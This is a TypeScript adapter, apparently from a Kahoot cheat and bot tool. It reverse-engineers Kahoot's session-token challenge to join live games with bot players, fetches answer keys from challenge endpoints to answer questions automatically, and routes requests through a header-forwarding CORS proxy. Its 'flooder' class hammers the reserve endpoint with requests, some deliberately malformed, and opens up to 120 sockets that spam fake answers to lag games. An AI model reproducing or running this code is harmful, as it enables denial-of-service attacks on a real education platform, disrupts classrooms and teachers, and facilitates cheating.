// Kahoot adapter — reverse-engineered against the live client protocol
// (kahoot.js-latest / public kahoot.it traffic).
//
// Live join flow:
//   1. GET https://kahoot.it/reserve/session/{PIN}/?{ts}
//        response header  x-kahoot-session-token  (base64)
//        response body    { challenge: "<js function>", ... }
//   2. token = XOR( base64_decode(header), solveChallenge(challenge) )
//   3. wss://kahoot.it/cometd/{PIN}/{token}
//      /meta/handshake (timesync ext)
//      /meta/connect   (ack + timesync) -> connected
//      publish /service/controller {type:"login", content: JSON device}
//      wait /service/controller {type:"loginResponse"}
//   4. questions arrive on /service/player: data.id 1 = ready, 2 = start
//      data.content is JSON with questionIndex / gameBlockType /
//      quizQuestionAnswers / timeAvailable
//   5. answer: publish /service/controller
//        { id:45, type:"message", content: JSON.stringify({
//            choice|text, questionIndex, meta:{lag}, type: gameBlockType }) }
//
// Two hard browser constraints, both surfaced to the user:
//   - The token header is only readable if the response exposes it via CORS.
//     A proxy that forwards x-kahoot-session-token is required for live games.
//   - Challenge solving uses the Function constructor, so a strict CSP blocks it.
//
// Challenge/preview games (PIN beginning with 0) are fetched from
// /rest/challenges/pin/{PIN} and DO expose a correct-answer key.

import type { Capabilities, GameInfo, LagMode, Question } from '../types';
import type {
  AdapterLog,
  BotConnection,
  BotHandlers,
  Flooder,
  PlatformAdapter,
} from './base';
import { randomId, withProxy, withWsProxy } from './http';
import { safeJsonParse, sleep } from '../core/util';

const ORIGIN = 'https://kahoot.it';
const WS_BASE = 'wss://kahoot.it/cometd';

const CAPS: Capabilities = {
  join: true,
  extract: true,
  autoAnswer: true,
  manualAnswer: true,
  lag: true,
  cosmetic: false,
  scoreHack: false,
  typedAnswers: true,
  imageQuestions: true,
};

interface Timesync {
  l: number;
  o: number;
}

// ---------- token layer ----------

function b64decode(input: string): string {
  const norm = input.replace(/-/g, '+').replace(/_/g, '/');
  const pad = norm.length % 4 ? '='.repeat(4 - (norm.length % 4)) : '';
  return atob(norm + pad);
}

/** Mirror of kahoot.js solveChallenge: run the server's JS, take its return. */
function solveChallenge(challenge: string): string {
  let c = challenge
    .replace(/(\u0009|\u2003)/gm, '')
    .replace(/this /gm, 'this')
    .replace(/ *\. */gm, '.')
    .replace(/ *\( */gm, '(')
    .replace(/ *\) */gm, ')')
    .replace('console.', '');
  c = c
    .replace('this.angular.isObject(offset)', 'true')
    .replace('this.angular.isString(offset)', 'true')
    .replace('this.angular.isDate(offset)', 'true')
    .replace('this.angular.isArray(offset)', 'true');

  const prelude =
    'var _={replace:function(){var a=arguments;var s=a[0];return s.replace(a[1],a[2]);}};' +
    'var log=function(){};return ';
  // The challenge is supplied by kahoot.it. A restrictive CSP will throw here.
  // eslint-disable-next-line no-new-func
  const solver = new Function(prelude + c);
  return String(solver());
}

function concatTokens(headerToken: string, challengeToken: string): string {
  let out = '';
  for (let i = 0; i < headerToken.length; i += 1) {
    const a = headerToken.charCodeAt(i);
    const b = challengeToken.charCodeAt(i % challengeToken.length);
    out += String.fromCharCode(a ^ b);
  }
  return out;
}

interface SessionResult {
  token: string;
  data: any;
}

async function fetchSessionToken(pin: string, log: AdapterLog): Promise<SessionResult> {
  const url = `${ORIGIN}/reserve/session/${encodeURIComponent(pin)}/?${Date.now()}`;
  let res: Response;
  try {
    res = await fetch(withProxy(url), {
      method: 'GET',
      credentials: 'include',
      cache: 'no-store',
      headers: { accept: '*/*' },
    });
  } catch (err) {
    throw new Error(`reserve/session blocked (CORS/network): ${(err as Error).message}`);
  }
  if (!res.ok) throw new Error(`reserve/session -> ${res.status}`);
  const body = safeJsonParse<any>(await res.text()) ?? {};
  const header = res.headers.get('x-kahoot-session-token');
  let headerToken = '';
  if (header) headerToken = b64decode(header);
  if (!headerToken) {
    // A forwarding proxy may surface the token in the body instead.
    headerToken = String(body.sessionToken ?? body.token ?? '');
  }
  if (!headerToken) {
    throw new Error(
      'x-kahoot-session-token not exposed to this origin. Set a CORS proxy that forwards that header.',
    );
  }
  if (typeof body.challenge !== 'string') {
    throw new Error('no challenge in session response');
  }
  let challengeToken = '';
  try {
    challengeToken = solveChallenge(body.challenge);
  } catch (err) {
    throw new Error(`challenge eval blocked: ${(err as Error).message}`);
  }
  const token = concatTokens(headerToken, challengeToken);
  log('info', 'session token solved');
  return { token, data: body };
}

// ---------- question mapping ----------

function blockType(t: string): Question['type'] {
  if (t === 'word_cloud' || t === 'open_ended' || t === 'type_answer') return 'type';
  return 'quiz';
}

function mapKahootQuestions(raw: any): Question[] {
  const src = raw?.kahoot ?? raw;
  const arr: any[] = Array.isArray(src?.questions) ? src.questions : [];
  return arr.map((q, i) => {
    const choices = Array.isArray(q?.choices)
      ? q.choices.map((c: any, ci: number) => ({
          id: ci,
          text: String(c?.answer ?? c?.text ?? c?.choice ?? `Choice ${ci + 1}`),
        }))
      : [];
    const correct = Array.isArray(q?.choices)
      ? q.choices
          .map((c: any, ci: number) => (c?.correct ? ci : -1))
          .filter((n: number) => n >= 0)
      : [];
    return {
      index: i,
      total: arr.length,
      text: String(q?.question ?? q?.title ?? `Question ${i + 1}`),
      type: blockType(String(q?.type ?? 'quiz')),
      choices,
      correct,
      confidence: correct.length > 0 ? 0.96 : 0,
      image: typeof q?.image === 'string' ? q.image : undefined,
    };
  });
}

// ---------- live bot ----------

class KahootBot implements BotConnection {
  name: string;
  private ws: WebSocket | null = null;
  private clientId = '';
  private msgId = 0;
  private timesync: Timesync = { l: 0, o: 0 };
  private leaveRequested = false;
  private current: { index: number; type: string; choices: number } | null = null;
  private questionStartTime = 0;

  private announceHandshake!: () => void;
  private failHandshake!: (e: Error) => void;
  private handshakeDone: Promise<void>;

  private announceLogin!: () => void;
  private failLogin!: (e: Error) => void;
  private loginDone: Promise<void>;

  constructor(
    private readonly pin: string,
    name: string,
    private readonly handlers: BotHandlers,
    private readonly log: AdapterLog,
    private readonly cache: () => Question[],
    private readonly token: string,
    private readonly onDrop: (bot: KahootBot) => void,
  ) {
    this.name = name;
    this.handshakeDone = new Promise<void>((resolve, reject) => {
      this.announceHandshake = resolve;
      this.failHandshake = reject;
    });
    this.loginDone = new Promise<void>((resolve, reject) => {
      this.announceLogin = resolve;
      this.failLogin = reject;
    });
  }

  private send(payload: Record<string, unknown>): void {
    if (!this.ws || this.ws.readyState !== WebSocket.OPEN) return;
    const id = String(++this.msgId);
    const msg = { ...payload, id };
    try {
      this.ws.send(JSON.stringify([msg]));
      this.handlers.onPacket?.('out', msg);
    } catch {
      /* socket closed */
    }
  }

  async connect(): Promise<void> {
    const wsUrl = `${WS_BASE}/${encodeURIComponent(this.pin)}/${this.token}`;
    try {
      this.ws = new WebSocket(withWsProxy(wsUrl));
    } catch {
      this.ws = new WebSocket(
        withWsProxy(`${WS_BASE}/${encodeURIComponent(this.pin)}/${encodeURIComponent(this.token)}`),
      );
    }
    await new Promise<void>((resolve, reject) => {
      const ws = this.ws!;
      ws.addEventListener('open', () => resolve(), { once: true });
      ws.addEventListener('error', () => reject(new Error('kahoot socket error')), { once: true });
    });

    this.ws.addEventListener('message', (ev) => this.onMessage(ev.data));
    this.ws.addEventListener('close', () => {
      if (!this.leaveRequested) {
        this.handlers.onStatus?.('kicked', 'socket closed');
        this.onDrop(this);
      }
    });

    // handshake (timesync)
    this.send({
      channel: '/meta/handshake',
      version: '1.0',
      minimumVersion: '1.0',
      supportedConnectionTypes: ['websocket', 'long-polling'],
      ext: { ack: true, timesync: { l: 0, o: 0, tc: Date.now() } },
    });

    await Promise.race([
      this.handshakeDone,
      new Promise<never>((_, reject) => setTimeout(() => reject(new Error('handshake timeout')), 12_000)),
    ]);

    await sleep(500);
    this.send({
      channel: '/service/controller',
      clientId: this.clientId,
      data: {
        gameid: this.pin,
        host: 'kahoot.it',
        name: this.name,
        type: 'login',
        content: JSON.stringify({
          device: {
            userAgent: navigator.userAgent,
            screen: { width: window.screen.width, height: window.screen.height },
          },
        }),
      },
    });

    await Promise.race([
      this.loginDone,
      new Promise<never>((_, reject) => setTimeout(() => reject(new Error('login timeout')), 12_000)),
    ]);
    this.handlers.onStatus?.('joined');
  }

  private onMessage(raw: unknown): void {
    if (typeof raw !== 'string') return;
    const msgs = safeJsonParse<any[]>(raw);
    if (!Array.isArray(msgs)) return;
    for (const m of msgs) {
      this.handlers.onPacket?.('in', m);
      if (m.channel === '/meta/handshake') this.onHandshake(m);
      else if (m.channel === '/meta/connect') this.onConnect(m);
      else if (m.channel === '/service/controller') this.onController(m.data);
      else if (m.channel === '/service/player') this.onPlayer(m.data);
      else if (m.channel === '/meta/disconnect') this.ws?.close();
    }
  }

  private onHandshake(m: any): void {
    if (!m.clientId) {
      this.failHandshake(new Error(m.error ?? 'handshake rejected'));
      this.ws?.close();
      return;
    }
    this.clientId = m.clientId;
    const t = m.ext?.timesync ?? {};
    const p = typeof t.p === 'number' ? t.p : 0;
    const now = Date.now();
    this.timesync.l = Math.round((now - (t.tc ?? now) - p) / 2);
    this.timesync.o = (t.ts ?? 0) - (t.tc ?? now) - this.timesync.l;

    this.send({
      channel: '/meta/connect',
      clientId: this.clientId,
      advice: { timeout: 0 },
      ext: { ack: 0, timesync: { l: this.timesync.l, o: this.timesync.o, tc: Date.now() } },
    });
  }

  private onConnect(m: any): void {
    if (!this.clientId || !m.ext) return;
    this.send({
      channel: '/meta/connect',
      clientId: this.clientId,
      ext: {
        ack: m.ext.ack ?? true,
        timesync: { l: this.timesync.l, o: this.timesync.o, tc: Date.now() },
      },
    });
    if (!this.handshakeDoneResolved) {
      this.handshakeDoneResolved = true;
      this.announceHandshake();
    }
  }

  private handshakeDoneResolved = false;

  private onController(data: any): void {
    if (!data) return;
    if (data.type === 'loginResponse') {
      if (data.error) {
        this.failLogin(new Error(String(data.description ?? data.error ?? 'login rejected')));
      } else {
        this.announceLogin();
        // Namerator handshake, same as the official client.
        for (let i = 0; i < 2; i += 1) {
          this.send({
            channel: '/service/controller',
            clientId: this.clientId,
            data: {
              id: 16,
              type: 'message',
              gameid: this.pin,
              host: 'kahoot.it',
              content: JSON.stringify({ usingNamerator: false }),
            },
          });
        }
      }
      return;
    }
    if (data.type === 'answerResponse') {
      const score = Number(data.score ?? data.points ?? data.totalScore);
      if (Number.isFinite(score)) this.handlers.onScore?.(score);
    }
  }

  private onPlayer(data: any): void {
    if (!data) return;
    try {
      if (data.id === 1) {
        const c = JSON.parse(data.content);
        this.current = {
          index: Number(c.questionIndex ?? 0),
          type: String(c.gameBlockType ?? 'quiz'),
          choices: Number(
            Array.isArray(c.quizQuestionAnswers)
              ? c.quizQuestionAnswers[c.questionIndex] ?? 0
              : c.quizQuestionAnswers ?? 0,
          ),
        };
      } else if (data.id === 2) {
        const c = JSON.parse(data.content);
        const index = Number(c.questionIndex ?? 0);
        const type = String(c.gameBlockType ?? 'quiz');
        const choices = Number(
          Array.isArray(c.quizQuestionAnswers)
            ? c.quizQuestionAnswers[index] ?? 0
            : c.quizQuestionAnswers ?? 0,
        );
        this.current = { index, type, choices };
        this.questionStartTime = Date.now();

        const cached = this.cache().find((q) => q.index === index);
        const q: Question = cached
          ? { ...cached, type: blockType(type) }
          : {
              index,
              total: Array.isArray(c.quizQuestionAnswers) ? c.quizQuestionAnswers.length : index + 1,
              text: `Question ${index + 1} · ${type.replace(/_/g, ' ')}`,
              type: blockType(type),
              choices: Array.from({ length: Math.max(0, choices) }, (_, i) => ({
                id: i,
                text: `Choice ${i + 1}`,
              })),
              correct: [],
              confidence: 0,
            };
        this.handlers.onQuestion?.(q);
      }
    } catch (err) {
      this.log('warn', `player packet parse failed: ${(err as Error).message}`);
    }
  }

  async answer(value: number | string): Promise<boolean> {
    if (!this.current) return false;
    const wait = Date.now() - this.questionStartTime;
    if (wait < 250) await sleep(250 - wait);
    const { type, index } = this.current;
    const meta = { lag: this.timesync.l || 30 };
    let content: Record<string, unknown>;
    if (type === 'word_cloud' || type === 'open_ended') {
      content = { text: String(value), questionIndex: index, meta, type };
    } else if (type === 'multiple_select_quiz' || type === 'multiple_select_poll' || type === 'jumble') {
      content = { choice: Array.isArray(value) ? value : [value], questionIndex: index, meta, type };
    } else {
      content = { choice: Number(value), questionIndex: index, meta, type };
    }
    this.send({
      channel: '/service/controller',
      clientId: this.clientId,
      data: {
        gameid: this.pin,
        host: 'kahoot.it',
        id: 45,
        type: 'message',
        content: JSON.stringify(content),
      },
    });
    this.handlers.onStatus?.('answering');
    return true;
  }

  async leave(): Promise<void> {
    this.leaveRequested = true;
    try {
      this.send({ channel: '/meta/disconnect', clientId: this.clientId, ext: { timesync: Date.now() } });
    } catch {
      /* ignore */
    }
    try {
      this.ws?.close();
    } catch {
      /* ignore */
    }
  }
}

// ---------- flooder ----------

class KahootFlooder implements Flooder {
  private sockets = new Set<WebSocket>();
  private disposed = false;

  constructor(
    private readonly pin: string,
    private readonly mode: LagMode,
    private readonly log: AdapterLog,
    private readonly getToken: () => string,
  ) {}

  async burst(): Promise<number> {
    if (this.disposed) return 0;
    let sent = 0;

    if (this.mode === 'rejoin' || this.mode === 'mix' || this.mode === 'malformed') {
      // Hammering the reserve endpoint is the cheapest per-packet load and does
      // not require a valid token.
      const path =
        this.mode === 'malformed'
          ? `${ORIGIN}/reserve/session/${encodeURIComponent(this.pin)}/${randomId(6)}?${Date.now()}`
          : `${ORIGIN}/reserve/session/${encodeURIComponent(this.pin)}/?${Date.now()}_${randomId(5)}`;
      try {
        void fetch(withProxy(path), { credentials: 'include', cache: 'no-store' }).catch(() => undefined);
        sent += 1;
      } catch {
        sent += 1;
      }
    }

    if ((this.mode === 'answer' || this.mode === 'mix') && this.sockets.size < 120) {
      const token = this.getToken();
      if (!token) return sent;
      let ws: WebSocket;
      try {
        ws = new WebSocket(withWsProxy(`${WS_BASE}/${encodeURIComponent(this.pin)}/${token}`));
      } catch {
        return sent;
      }
      this.sockets.add(ws);
      const kill = setTimeout(() => {
        try {
          ws.close();
        } catch {
          /* ignore */
        }
      }, 2500);
      ws.addEventListener('open', () => {
        try {
          ws.send(
            JSON.stringify([
              {
                channel: '/meta/handshake',
                version: '1.0',
                supportedConnectionTypes: ['websocket'],
                ext: { ack: true, timesync: { l: 0, o: 0, tc: Date.now() } },
                id: '1',
              },
            ]),
          );
          const content = JSON.stringify({
            choice: Math.floor(Math.random() * 4),
            questionIndex: 0,
            meta: { lag: 30 },
            type: 'quiz',
          });
          for (let i = 0; i < 6; i += 1) {
            ws.send(
              JSON.stringify([
                {
                  channel: '/service/controller',
                  data: {
                    gameid: this.pin,
                    host: 'kahoot.it',
                    id: 45,
                    type: 'message',
                    content,
                  },
                  id: String(i + 2),
                },
              ]),
            );
            sent += 1;
          }
        } catch {
          /* ignore */
        }
      });
      ws.addEventListener('close', () => {
        clearTimeout(kill);
        this.sockets.delete(ws);
      });
      ws.addEventListener('error', () => {
        clearTimeout(kill);
        this.sockets.delete(ws);
      });
    }

    return sent;
  }

  dispose(): void {
    this.disposed = true;
    for (const ws of this.sockets) {
      try {
        ws.close();
      } catch {
        /* ignore */
      }
    }
    this.sockets.clear();
    this.log('info', 'kahoot flooder disposed');
  }
}

// ---------- adapter ----------

export class KahootAdapter implements PlatformAdapter {
  readonly id = 'kahoot' as const;
  readonly name = 'Kahoot';
  readonly color = '#7c3aed';
  readonly origin = ORIGIN;
  readonly caps = CAPS;
  readonly notes =
    'Live CometD + reserve-token challenge. A CORS proxy that forwards x-kahoot-session-token is required for live games; challenge games expose a full answer key.';

  private questions: Question[] = [];
  private lastToken = '';
  private live = new Set<KahootBot>();

  async preflight(pin: string, log: AdapterLog): Promise<void> {
    // One token solve before the pool. If CORS or the challenge blocks here,
    // every bot would fail the same way, so stop now.
    const session = await fetchSessionToken(pin, log);
    this.lastToken = session.token;
    log('info', 'preflight passed: session token solved');
  }

  async resolveGame(pin: string, log: AdapterLog): Promise<GameInfo> {
    // Challenge/preview games: full key available.
    const endpoints = [
      `${ORIGIN}/rest/challenges/pin/${encodeURIComponent(pin)}`,
      `https://create.kahoot.it/rest/kahoots/${encodeURIComponent(pin)}`,
    ];
    for (const url of endpoints) {
      try {
        const res = await fetch(withProxy(url), { credentials: 'include', cache: 'no-store' });
        if (!res.ok) continue;
        const raw = await res.json();
        const questions = mapKahootQuestions(raw);
        if (questions.length > 0) {
          this.questions = questions;
          const keyed = questions.filter((q) => q.correct.length > 0).length;
          log('success', `challenge resolved · ${questions.length} questions · ${keyed} keyed`);
          return {
            pin,
            title: String(raw?.kahoot?.title ?? raw?.title ?? `Kahoot ${pin}`),
            questionCount: questions.length,
            joined: false,
            questions,
            raw,
          };
        }
      } catch (err) {
        log('warn', `resolve failed: ${(err as Error).message}`);
      }
    }

    // Live game: the session body may still carry quiz data.
    try {
      const session = await fetchSessionToken(pin, log);
      this.lastToken = session.token;
      const questions = mapKahootQuestions(session.data);
      this.questions = questions;
      if (questions.length > 0) {
        log('success', `live session resolved · ${questions.length} questions`);
      } else {
        log('warn', 'live session accepted; no public question key in the payload');
      }
      return {
        pin,
        title: String(session.data?.kahoot?.title ?? `Kahoot ${pin}`),
        questionCount: questions.length,
        joined: false,
        questions,
        raw: session.data,
      };
    } catch (err) {
      log('warn', `live resolve: ${(err as Error).message}`);
    }

    throw new Error(`Could not resolve Kahoot PIN ${pin} (not a challenge or live game)`);
  }

  async join(
    pin: string,
    name: string,
    handlers: BotHandlers,
    log: AdapterLog,
  ): Promise<BotConnection> {
    let token = this.lastToken;
    if (!token) {
      const session = await fetchSessionToken(pin, log);
      token = session.token;
      this.lastToken = token;
    }
    const bot = new KahootBot(
      pin,
      name,
      handlers,
      log,
      () => this.questions,
      token,
      (b) => this.live.delete(b),
    );
    this.live.add(bot);
    await bot.connect();
    return bot;
  }

  async createFlooder(pin: string, mode: LagMode, log: AdapterLog): Promise<Flooder> {
    return new KahootFlooder(pin, mode, log, () => this.lastToken);
  }

  async disconnectAll(): Promise<void> {
    const snapshot = [...this.live];
    this.live.clear();
    await Promise.allSettled(snapshot.map((b) => b.leave()));
  }
}
